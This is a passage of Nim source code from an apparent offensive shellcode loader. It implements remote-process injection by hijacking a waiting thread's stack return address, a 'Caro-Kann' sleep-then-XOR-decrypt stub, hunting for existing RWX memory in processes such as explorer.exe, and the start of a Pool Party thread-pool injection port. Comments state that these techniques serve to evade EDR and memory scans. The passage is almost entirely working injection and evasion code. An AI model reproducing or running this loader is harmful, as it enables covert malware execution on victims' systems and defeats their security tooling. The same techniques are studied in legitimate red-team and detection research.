      var hProcess: HANDLE = 0
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var oa: OBJECT_ATTRIBUTES
        oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
        oa.RootDirectory = 0
        oa.ObjectName = nil
        oa.Attributes = 0
        oa.SecurityDescriptor = nil
        oa.SecurityQualityOfService = nil

        var cid: CLIENT_ID
        cid.UniqueProcess = cast[HANDLE](pid)
        cid.UniqueThread = 0

        let openStatus = NtOpenProcess(
          addr hProcess,
          PROCESS_VM_READ or PROCESS_VM_WRITE or PROCESS_VM_OPERATION or PROCESS_QUERY_INFORMATION,
          addr oa,
          addr cid
        )
        if openStatus != 0 or hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] NtOpenProcess failed: 0x{openStatus:08X}"
          return false
      else:
        hProcess = OpenProcess(
          PROCESS_VM_READ or PROCESS_VM_WRITE or PROCESS_VM_OPERATION or PROCESS_QUERY_INFORMATION,
          WINBOOL(FALSE),
          pid
        )
        if hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] OpenProcess failed: {GetLastError()}"
          return false

      # STEP 4: Allocate RW memory for encrypted shellcode
      var payloadAddr: PVOID = nil
      var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var status = NtAllocateVirtualMemory(
          hProcess,
          addr payloadAddr,
          0,
          addr payloadSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        payloadAddr = VirtualAllocEx(
          hProcess,
          nil,
          cast[SIZE_T](encryptedShellcode.len),
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if payloadAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAllocEx failed for encrypted shellcode"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated {encryptedShellcode.len} bytes at {cast[ULONGLONG](payloadAddr):#x} (encrypted shellcode)"

      # STEP 5: Write encrypted shellcode
      var bytesWritten: SIZE_T = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          payloadAddr,
          unsafeAddr encryptedShellcode[0],
          cast[SIZE_T](encryptedShellcode.len),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory failed: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          payloadAddr,
          unsafeAddr encryptedShellcode[0],
          cast[SIZE_T](encryptedShellcode.len),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory failed for encrypted shellcode"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {bytesWritten} bytes of encrypted shellcode"

      # STEP 6: Generate Caro-Kann inline stub (points to encrypted shellcode)
      # For WTH + CoE: Create separate wrapper, don't use inline CoE
      var caroStub: seq[byte]
      when USE_COE_WRAPPER:
        # Build 14-byte CoE wrapper that calls shellcode then loops
        var coeWrapper: array[14, byte] = [
          0x48'u8, 0xB8'u8,                          # mov rax, imm64
          0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr low 32>
          0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr high 32>
          0xFF'u8, 0xD0'u8,                          # call rax
          0xEB'u8, 0xFE'u8                           # jmp $ (infinite loop)
        ]

        # Patch wrapper with decrypted shellcode address
        let shellcodeAddrValue = cast[uint64](payloadAddr)
        copyMem(addr coeWrapper[2], unsafeAddr shellcodeAddrValue, 8)

        # Allocate CoE wrapper in remote process
        let wrapperSize = cast[SIZE_T](coeWrapper.len)
        var wrapperAddr: PVOID = VirtualAllocEx(hProcess, nil, wrapperSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if wrapperAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx (CoE wrapper) failed: {GetLastError()}"
          CloseHandle(hProcess)
          return false

        # Write CoE wrapper
        if WriteProcessMemory(hProcess, wrapperAddr, unsafeAddr coeWrapper[0], wrapperSize, nil) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (CoE wrapper) failed: {GetLastError()}"
          CloseHandle(hProcess)
          return false

        # Change wrapper to RX
        var wrapperOldProtect: DWORD
        if VirtualProtectEx(hProcess, wrapperAddr, wrapperSize, PAGE_EXECUTE_READ, addr wrapperOldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx (CoE wrapper) failed: {GetLastError()}"
          CloseHandle(hProcess)
          return false

        when defined(VERBOSE):
          echo &"[+] CoE wrapper allocated at: {cast[uint64](wrapperAddr):#x}"

        # Generate Caro stub to jump to wrapper (not shellcode directly)
        caroStub = generateCaroKannStub(payloadAddr, encryptedShellcode.len, xorKey, sleepMs, sleepAddr, ntProtectAddr, useCoEWrapper=false, jumpAddr=wrapperAddr)
      else:
        # Normal: generate Caro stub to jump directly to shellcode
        caroStub = generateCaroKannStub(payloadAddr, encryptedShellcode.len, xorKey, sleepMs, sleepAddr, ntProtectAddr, useCoEWrapper=false)

      when defined(VERBOSE):
        echo &"[+] Generated Caro-Kann stub: {caroStub.len} bytes"

      # STEP 7: Build WTH wrapper around Caro-Kann stub
      # With CoE: use simple JMP wrapper (no return expected)
      # Without CoE: use full CALL wrapper (expects return for cleanup)
      var fullPayload: seq[byte]
      when USE_COE_WRAPPER:
        # Simple JMP wrapper - doesn't expect return (for CoE infinite loop)
        # Structure: [8 bytes return placeholder][movabs rax, stubAddr; jmp rax]
        fullPayload = newSeq[byte](22 + caroStub.len)

        # First 8 bytes: return address placeholder (NOPs)
        for i in 0..<8:
          fullPayload[i] = 0x90

        # Bytes 8-21: JMP to Caro stub
        fullPayload[8] = 0x48   # REX.W
        fullPayload[9] = 0xB8   # MOV RAX, imm64
        # Caro stub will be written right after this wrapper at offset 22
        # So stub address in remote memory = remoteWrapperAddr + 22
        # We'll patch this after allocation
        for i in 10..17:
          fullPayload[i] = 0x90  # Placeholder, will be patched
        fullPayload[18] = 0xFF  # JMP RAX
        fullPayload[19] = 0xE0
        fullPayload[20] = 0x90  # NOP
        fullPayload[21] = 0x90  # NOP

        # Append Caro stub after wrapper
        for i in 0..<caroStub.len:
          fullPayload[22 + i] = caroStub[i]

        when defined(VERBOSE):
          echo &"[+] Built simple JMP wrapper for CoE: {fullPayload.len} bytes total (22 JMP + {caroStub.len} Caro)"
      else:
        # Normal: use full CALL wrapper that expects return
        fullPayload = buildWTHStub(caroStub)

        when defined(VERBOSE):
          echo &"[+] Built WTH wrapper: {fullPayload.len} bytes total (69 WTH + {caroStub.len} Caro)"

      # STEP 8: Find suitable WrQueue thread
      const SystemProcessInformation = SYSTEM_INFORMATION_CLASS(5)
      var bufSize: ULONG = 1024 * 1024
      var buffer: pointer = nil
      var enumStatus: NTSTATUS = 0xC0000004'i32

      while enumStatus == 0xC0000004'i32:
        if buffer != nil:
          dealloc(buffer)
        buffer = alloc(bufSize)
        if buffer == nil:
          when defined(VERBOSE):
            echo "[!] Failed to allocate buffer for thread enumeration"
          CloseHandle(hProcess)
          return false

        var returnLength: ULONG = 0
        enumStatus = NtQuerySystemInformation(
          SystemProcessInformation,
          buffer,
          bufSize,
          addr returnLength
        )
        if enumStatus == 0xC0000004'i32:
          bufSize = returnLength + 4096

      if enumStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtQuerySystemInformation failed: {enumStatus:#x}"
        if buffer != nil:
          dealloc(buffer)
        CloseHandle(hProcess)
        return false

      # Find target process
      var procInfo = cast[ptr SYSTEM_PROCESS_INFORMATION](buffer)
      var found = false

      while true:
        if cast[DWORD](procInfo.UniqueProcessId) == pid:
          found = true
          break
        if procInfo.NextEntryOffset == 0:
          break
        procInfo = cast[ptr SYSTEM_PROCESS_INFORMATION](
          cast[int](procInfo) + procInfo.NextEntryOffset.int
        )

      if not found:
        when defined(VERBOSE):
          echo &"[!] Process {pid} not found"
        dealloc(buffer)
        CloseHandle(hProcess)
        return false

      when defined(VERBOSE):
        echo &"[+] Found target process with {procInfo.NumberOfThreads} threads"

      # STEP 9: Find suitable WrQueue thread
      let threadCount = procInfo.NumberOfThreads
      let threadsPtr = addr procInfo.Threads[0]
      var suitableRsp: ULONGLONG = 0
      var originalReturn: ULONGLONG = 0
      var targetTid: DWORD = 0

      for i in 0..<threadCount:
        let threadInfo = cast[ptr SYSTEM_THREAD_INFORMATION](
          cast[int](threadsPtr) + i * sizeof(SYSTEM_THREAD_INFORMATION)
        )
        let tid = cast[DWORD](threadInfo.ClientId.UniqueThread)

        if threadInfo.ThreadState == Waiting and threadInfo.WaitReason == WrQueue:
          when defined(VERBOSE):
            echo &"[*] Found WrQueue thread TID {tid}"

          var hThread: HANDLE = 0
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var clientId: CLIENT_ID
            clientId.UniqueProcess = 0
            clientId.UniqueThread = cast[HANDLE](tid)

            var oa2: OBJECT_ATTRIBUTES
            oa2.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
            oa2.RootDirectory = 0
            oa2.ObjectName = nil
            oa2.Attributes = 0
            oa2.SecurityDescriptor = nil
            oa2.SecurityQualityOfService = nil

            let openStatus = NtOpenThread(addr hThread, THREAD_GET_CONTEXT or THREAD_QUERY_INFORMATION, addr oa2, addr clientId)
            if openStatus != 0:
              continue
          else:
            hThread = OpenThread(THREAD_GET_CONTEXT or THREAD_QUERY_INFORMATION, WINBOOL(FALSE), tid)
            if hThread == 0:
              continue

          var ctx: CONTEXT
          ctx.ContextFlags = CONTEXT_INTEGER or CONTEXT_CONTROL

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let ctxStatus = NtGetContextThread(hThread, addr ctx)
            CloseHandle(hThread)
            if ctxStatus != 0:
              continue
          else:
            if GetThreadContext(hThread, addr ctx) == 0:
              CloseHandle(hThread)
              continue
            CloseHandle(hThread)

          # Read return address from stack
          var retAddr: ULONGLONG = 0
          var bytesRead: SIZE_T = 0

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let readStatus = NtReadVirtualMemory(
              hProcess,
              cast[PVOID](ctx.Rsp),
              addr retAddr,
              cast[SIZE_T](sizeof(ULONGLONG)),
              addr bytesRead
            )
            if readStatus != 0 or bytesRead != sizeof(ULONGLONG):
              continue
          else:
            if ReadProcessMemory(
              hProcess,
              cast[LPVOID](ctx.Rsp),
              addr retAddr,
              sizeof(ULONGLONG),
              addr bytesRead
            ) == 0 or bytesRead != sizeof(ULONGLONG):
              continue

          if not checkReturnTarget(retAddr):
            continue

          suitableRsp = ctx.Rsp
          originalReturn = retAddr
          targetTid = tid

          when defined(VERBOSE):
            echo &"[+] Selected thread TID {tid}, RSP: {ctx.Rsp:#x}, Return: {retAddr:#x}"
          break

      dealloc(buffer)

      if suitableRsp == 0:
        when defined(VERBOSE):
          echo "[!] No suitable WrQueue thread found"
        CloseHandle(hProcess)
        return false

      # STEP 10: Allocate memory for full WTH+Caro payload
      var stubAddr: PVOID = nil
      var stubSize: SIZE_T = cast[SIZE_T](fullPayload.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtAllocateVirtualMemory(
          hProcess,
          addr stubAddr,
          0,
          addr stubSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed for stub: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        stubAddr = VirtualAllocEx(
          hProcess,
          nil,
          cast[SIZE_T](fullPayload.len),
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if stubAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAllocEx failed for WTH stub"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated {fullPayload.len} bytes at {cast[ULONGLONG](stubAddr):#x} (WTH+Caro stub)"

      # STEP 10.5: Patch JMP wrapper address if using CoE wrapper
      when USE_COE_WRAPPER:
        # Caro stub is at offset 22 in fullPayload, so remote addr is stubAddr + 22
        let caroStubRemoteAddr = cast[uint64](stubAddr) + 22
        copyMem(addr fullPayload[10], unsafeAddr caroStubRemoteAddr, 8)
        when defined(VERBOSE):
          echo &"[*] Patched JMP wrapper to target Caro stub at: {caroStubRemoteAddr:#x}"

      # STEP 11: Write full WTH+Caro payload
      bytesWritten = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          stubAddr,
          unsafeAddr fullPayload[0],
          cast[SIZE_T](fullPayload.len),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory failed for stub: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          stubAddr,
          unsafeAddr fullPayload[0],
          cast[SIZE_T](fullPayload.len),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory failed for stub"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {bytesWritten} bytes of WTH+Caro stub"

      # STEP 12: Write original return address at offset 0
      bytesWritten = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          stubAddr,
          addr originalReturn,
          sizeof(ULONGLONG),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] Failed to write original return: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          stubAddr,
          addr originalReturn,
          sizeof(ULONGLONG),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] Failed to write original return"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote original return address ({originalReturn:#x})"

      # STEP 13: Change stub protection to RX
      var oldProtect: ULONG = 0
      var protectAddr: PVOID = stubAddr
      var protectSize: SIZE_T = cast[SIZE_T](fullPayload.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtProtectVirtualMemory(
          hProcess,
          addr protectAddr,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory failed: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if VirtualProtectEx(
          hProcess,
          stubAddr,
          cast[SIZE_T](fullPayload.len),
          PAGE_EXECUTE_READ,
          addr oldProtect
        ) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx failed"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo "[+] Changed stub protection to RX"

      # STEP 14: Hijack thread - overwrite stack return to point to WTH stub+8
      let stubEntry = cast[ULONGLONG](stubAddr) + 8  # Skip 8-byte return placeholder
      bytesWritten = 0

      when defined(VERBOSE):
        echo &"[*] Hijacking thread {targetTid}: overwriting RSP {suitableRsp:#x} with {stubEntry:#x}"

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](suitableRsp),
          addr stubEntry,
          sizeof(ULONGLONG),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] Failed to overwrite return address: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](suitableRsp),
          addr stubEntry,
          sizeof(ULONGLONG),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] Failed to overwrite return address"
          CloseHandle(hProcess)
          return false

      CloseHandle(hProcess)

      when defined(VERBOSE):
        echo "[+] WTH + Caro-Kann XOR2 injection successful!"
        echo &"[*] Thread {targetTid} will execute when it wakes up:"
        echo &"[*]   1. WTH stub preserves registers"
        echo &"[*]   2. Caro-Kann stub sleeps {sleepMs}ms"
        echo &"[*]   3. Decrypts shellcode with XOR key {xorKey:#x}"
        echo &"[*]   4. Executes decrypted shellcode"
        echo &"[*]   5. WTH stub restores registers and returns"

      return true

#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_CARO_KANN:
    # Simplified Caro-Kann: Instead of extracting a decryptor stub,
    # we use delayed decryption with a wrapper thread proc

    type CaroKannContext = object
      encryptedAddr: PVOID
      size: SIZE_T
      xorKey: uint32
      sleepTime: DWORD

    proc caroKannThreadProc(param: PVOID): DWORD {.stdcall.} =
      # This is our "clean" wrapper that kernel scans will see
      # The real encrypted payload is stored separately in RW memory

      let ctx = cast[ptr CaroKannContext](param)

      when defined(VERBOSE):
        echo &"[*] Caro-Kann: Sleeping {ctx.sleepTime}ms to avoid scan..."

      # Sleep to let memory scan pass
      Sleep(ctx.sleepTime)

      when defined(VERBOSE):
        echo "[*] Caro-Kann: Decrypting payload..."

      # XOR decrypt in-place
      let payloadBytes = cast[ptr UncheckedArray[byte]](ctx.encryptedAddr)
      for i in 0..<ctx.size:
        payloadBytes[i] = payloadBytes[i] xor byte((ctx.xorKey shr ((i mod 4) * 8)) and 0xFF)

      when defined(VERBOSE):
        echo "[*] Caro-Kann: Changing memory protection to RX..."

      # Change memory protection to RX
      var oldProtect: ULONG
      var protectAddr: PVOID = ctx.encryptedAddr
      var protectSize: SIZE_T = ctx.size

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status = NtProtectVirtualMemory(
          cast[HANDLE](-1),
          addr protectAddr,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        when defined(VERBOSE):
          if status != 0:
            echo &"[!] NtProtectVirtualMemory failed: {status:#x}"
          else:
            echo "[+] Memory protection changed to RX"
      else:
        if VirtualProtect(protectAddr, protectSize, PAGE_EXECUTE_READ, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtect failed"
          return 1

      when defined(VERBOSE):
        echo "[*] Caro-Kann: Executing decrypted payload..."

      # Jump to decrypted payload
      let shellcodeProc = cast[proc() {.cdecl.}](ctx.encryptedAddr)
      shellcodeProc()

      return 0

#═══════════════════════════════════════════════════════════════


#═══════════════════════════════════════════════════════════════
# RWX MEMORY HUNTING - STEALTH INJECTION
#═══════════════════════════════════════════════════════════════
# Finds existing RWX memory regions in target processes instead
# of creating new RWX allocations (evades EDR monitoring)
#
# Strategy:
#  1. Find target process by name (OneDrive.exe, explorer.exe, etc.)
#  2. Scan memory for committed RWX regions
#  3. Return first region >= min_size (stops immediately - no full scan)
#  4. Compatible with --indirect-syscalls, --direct-syscalls, and clean WinAPI
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_RWX_HUNT:
    # Memory protection constants
    const
      MEM_COMMIT: ULONG = 0x1000
      PAGE_EXECUTE_READWRITE: ULONG = 0x40
      PROCESS_VM_WRITE: DWORD = 0x0020
      PROCESS_VM_OPERATION: DWORD = 0x0008
      PROCESS_VM_READ: DWORD = 0x0010
      PROCESS_QUERY_INFORMATION: DWORD = 0x0400

    # Find ALL process PIDs by name (returns seq of all matching PIDs)
    proc findAllProcessesByName(targetName: string): seq[DWORD] =
      result = @[]
      var pe32: PROCESSENTRY32
      pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

      let hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
      if hSnapshot == cast[HANDLE](-1):
        when defined(VERBOSE):
          echo "[!] CreateToolhelp32Snapshot failed"
        return result

      # Collect ALL matching processes
      if Process32First(hSnapshot, addr pe32) != 0:
        while true:
          let procName = ($cast[cstring](addr pe32.szExeFile)).toLowerAscii()
          if procName == targetName.toLowerAscii():
            result.add(pe32.th32ProcessID)

          if Process32Next(hSnapshot, addr pe32) == 0:
            break

      CloseHandle(hSnapshot)

      when defined(VERBOSE):
        echo &"[*] Found {result.len} process(es) named {targetName}"

    # Scan process for RWX regions (stops at first match)
    proc findRwxRegion*(hProcess: HANDLE, minSize: SIZE_T): (PVOID, SIZE_T) =
      var address: uint64 = 0
      var mbi: MEMORY_BASIC_INFORMATION

      when defined(VERBOSE):
        echo &"[*] Scanning for RWX region >= {minSize} bytes..."

      # Scan memory regions until first RWX found
      while address < 0x7FFFFFFFFFFF'u64:  # Max user-mode address
        # Query memory region (syscall or WinAPI fallback)
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var retLen: SIZE_T
          let status = NtQueryVirtualMemory(
            hProcess,
            cast[PVOID](address),
            0,  # MemoryBasicInformation
            addr mbi,
            cast[SIZE_T](sizeof(MEMORY_BASIC_INFORMATION)),
            addr retLen
          )

          if status != 0 or mbi.RegionSize == 0:
            break
        else:
          # Clean WinAPI fallback
          let size = VirtualQueryEx(hProcess, cast[LPCVOID](address), addr mbi, sizeof(MEMORY_BASIC_INFORMATION))
          if size == 0 or mbi.RegionSize == 0:
            break

        # Check if region is committed RWX with sufficient size
        if mbi.State == MEM_COMMIT and
           mbi.Protect == PAGE_EXECUTE_READWRITE and
           mbi.RegionSize >= minSize and
           mbi.BaseAddress != nil:

          when defined(VERBOSE):
            echo &"[+] Found RWX region: 0x{cast[uint64](mbi.BaseAddress):016X} ({mbi.RegionSize} bytes)"

          return (mbi.BaseAddress, mbi.RegionSize)

        # Move to next region
        address = cast[uint64](mbi.BaseAddress) + cast[uint64](mbi.RegionSize)
        if address == 0:
          break

      return (nil, 0)

    # Find and open target process with RWX region
    # Loops through ALL processes with matching name until one with viable RWX is found
    proc huntRwxTarget*(targetProcess: string, minSize: SIZE_T): (HANDLE, PVOID, SIZE_T) =
      when defined(VERBOSE):
        echo &"[*] RWX hunting target: {targetProcess}"

      # Find ALL processes by name
      let pids = findAllProcessesByName(targetProcess)
      if pids.len == 0:
        when defined(VERBOSE):
          echo &"[!] Process not found: {targetProcess}"
        return (0, nil, 0)

      # Required access for injection
      const PROCESS_CREATE_THREAD = 0x0002
      let desiredAccess = PROCESS_VM_WRITE or PROCESS_VM_OPERATION or
                         PROCESS_QUERY_INFORMATION or PROCESS_VM_READ or PROCESS_CREATE_THREAD

      # Try each PID until we find one with viable RWX region
      for pid in pids:
        when defined(VERBOSE):
          echo &"[*] Trying {targetProcess} (PID: {pid})..."

        var hProcess: HANDLE = 0

        # Use syscall abstraction (works with all modes)
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var oa: OBJECT_ATTRIBUTES
          oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
          oa.RootDirectory = 0
          oa.ObjectName = nil
          oa.Attributes = 0
          oa.SecurityDescriptor = nil
          oa.SecurityQualityOfService = nil

          var cid: CLIENT_ID
          cid.UniqueProcess = cast[HANDLE](pid)
          cid.UniqueThread = 0

          let status = NtOpenProcess(addr hProcess, desiredAccess, addr oa, addr cid)
          if status != 0 or hProcess == 0:
            when defined(VERBOSE):
              echo &"[!] NtOpenProcess failed for PID {pid}: 0x{status:08X}"
            continue  # Try next PID
        else:
          # Clean WinAPI fallback
          hProcess = OpenProcess(desiredAccess, FALSE, pid)
          if hProcess == 0:
            when defined(VERBOSE):
              echo &"[!] OpenProcess failed for PID {pid}: {GetLastError()}"
            continue  # Try next PID

        # Scan for RWX region in this process
        let (rwxAddr, rwxSize) = findRwxRegion(hProcess, minSize)

        if rwxAddr != nil:
          # Found viable target!
          when defined(VERBOSE):
            echo &"[+] Found viable RWX in {targetProcess} (PID: {pid})"
          return (hProcess, rwxAddr, rwxSize)

        # No RWX in this process, close and try next
        when defined(VERBOSE):
          echo &"[-] No RWX region in PID {pid}, trying next..."
        CloseHandle(hProcess)

      # No viable target found after trying all PIDs
      when defined(VERBOSE):
        echo &"[!] No suitable RWX region found in any {targetProcess} process"
      return (0, nil, 0)

    # Helper function for integration with other techniques that use PID directly
    # Used by Worker Factory, TP_TIMER, Pool Party when combined with RWX Hunter
    proc findRWXInProcess*(targetPid: DWORD, minSize: SIZE_T): tuple[found: bool, address: PVOID, size: SIZE_T, handle: HANDLE] =
      ## Find existing RWX region in specific target process (by PID)
      ## Returns (true, address, size, handle) if found, (false, nil, 0, 0) otherwise
      ## Note: Caller must close handle when done

      when defined(VERBOSE):
        echo &"[*] RWX hunting in PID {targetPid}..."

      # Required access for injection
      const PROCESS_CREATE_THREAD = 0x0002
      let desiredAccess = PROCESS_VM_WRITE or PROCESS_VM_OPERATION or
                         PROCESS_QUERY_INFORMATION or PROCESS_VM_READ or PROCESS_CREATE_THREAD

      var hProcess: HANDLE = 0

      # Open process (syscall or WinAPI)
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var oa: OBJECT_ATTRIBUTES
        oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
        oa.RootDirectory = 0
        oa.ObjectName = nil
        oa.Attributes = 0
        oa.SecurityDescriptor = nil
        oa.SecurityQualityOfService = nil

        var cid: CLIENT_ID
        cid.UniqueProcess = cast[HANDLE](targetPid)
        cid.UniqueThread = 0

        let status = NtOpenProcess(addr hProcess, desiredAccess, addr oa, addr cid)
        if status != 0 or hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] NtOpenProcess failed for PID {targetPid}: 0x{status:08X}"
          return (false, nil, 0, 0)
      else:
        # Clean WinAPI fallback
        hProcess = OpenProcess(desiredAccess, FALSE, targetPid)
        if hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] OpenProcess failed for PID {targetPid}: {GetLastError()}"
          return (false, nil, 0, 0)

      # Scan for RWX region
      let (rwxAddr, rwxSize) = findRwxRegion(hProcess, minSize)

      if rwxAddr != nil:
        when defined(VERBOSE):
          echo &"[+] Found RWX region in PID {targetPid}: 0x{cast[uint64](rwxAddr):016X} ({rwxSize} bytes)"
        return (true, rwxAddr, rwxSize, hProcess)
      else:
        when defined(VERBOSE):
          echo &"[-] No suitable RWX region found in PID {targetPid}"
        CloseHandle(hProcess)
        return (false, nil, 0, 0)


##[
  Pool Party TP_WAIT - Thread Pool Injection

  SafeBreach Black Hat EU 2023 Research
  Type: ioport (IoCompletion handle hijacking)
  Subtype: wait (TP_WAIT work item)

  Complete 1:1 port from working Nim PoC
  Reference: https://github.com/SafeBreach-Labs/PoolParty
]##

when USE_POOL_PARTY_WAIT:
  # MINIMAL context stub - stack alignment only, NO register zeroing
  proc buildContextInitStub(beaconAddr: PVOID): seq[byte] =
    var stub = newSeq[byte](60); var i = 0
    stub[i] = 0x53; i.inc; stub[i] = 0x55; i.inc; stub[i] = 0x56; i.inc; stub[i] = 0x57; i.inc
    stub[i] = 0x41; stub[i+1] = 0x54; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x55; i.inc(2)
    stub[i] = 0x41; stub[i+1] = 0x56; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x57; i.inc(2)
    stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xE5; i.inc(3)
    stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xE4; stub[i+3] = 0xF0; i.inc(4)
    stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xEC; stub[i+3] = 0x28; i.inc(4)
    stub[i] = 0x48; stub[i+1] = 0xB8; i.inc(2); copyMem(addr stub[i], unsafeAddr beaconAddr, 8); i.inc(8)
    stub[i] = 0xFF; stub[i+1] = 0xD0; i.inc(2)
    stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xEC; i.inc(3); stub[i] = 0x41; stub[i+1] = 0x5F; i.inc(2)
    stub[i] = 0x41; stub[i+1] = 0x5E; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x5D; i.inc(2)
    stub[i] = 0x41; stub[i+1] = 0x5C; i.inc(2); stub[i] = 0x5F; i.inc; stub[i] = 0x5E; i.inc
    stub[i] = 0x5D; i.inc; stub[i] = 0x5B; i.inc; stub[i] = 0xC3; i.inc
    stub.setLen(i); return stub

  #[
    Helper Templates
  ]#
  template WIN32_ERR_POOL_PARTY(s: string) =
    when defined(debugPoolParty):
      echo "[!] ", s, " Failed With Error: ", GetLastError()

  template NTAPI_ERR_POOL_PARTY(a: string, s: NTSTATUS) =
    when defined(debugPoolParty):
      echo "[!] ", a, " Failed With Status: 0x", s.toHex

  template label(name, body) =
    {.emit: astToStr(name) & ":".}
    body

  template goto(name) =
    {.emit: "goto " & astToStr(name) & ";".}

  #[
    CRT usage
  ]#
  proc wcsncmp(string1, string2: pointer, count: int): int {.stdcall, importc:"wcsncmp", header:"<string.h>".}
  proc wcslen(string1: pointer): int {.stdcall, importc:"wcslen", header:"<string.h>".}

  #[
    Process Handle Objects
  ]#
  type
    PROCESS_HANDLE_TABLE_ENTRY_INFO* {.pure.} = object
      HandleValue*: HANDLE
      HandleCount*: ULONG_PTR
      PointerCount*: ULONG_PTR
      GrantedAccess*: ACCESS_MASK
      ObjectTypeIndex*: ULONG
      HandleAttributes*: ULONG
      Reserved*: ULONG
    PPROCESS_HANDLE_TABLE_ENTRY_INFO* = ptr PROCESS_HANDLE_TABLE_ENTRY_INFO

    PROCESS_HANDLE_SNAPSHOT_INFORMATION* {.pure.} = object
      NumberOfHandles*: ULONG_PTR
      Reserved*: ULONG_PTR
      Handles*: array[ANYSIZE_ARRAY, PROCESS_HANDLE_TABLE_ENTRY_INFO]
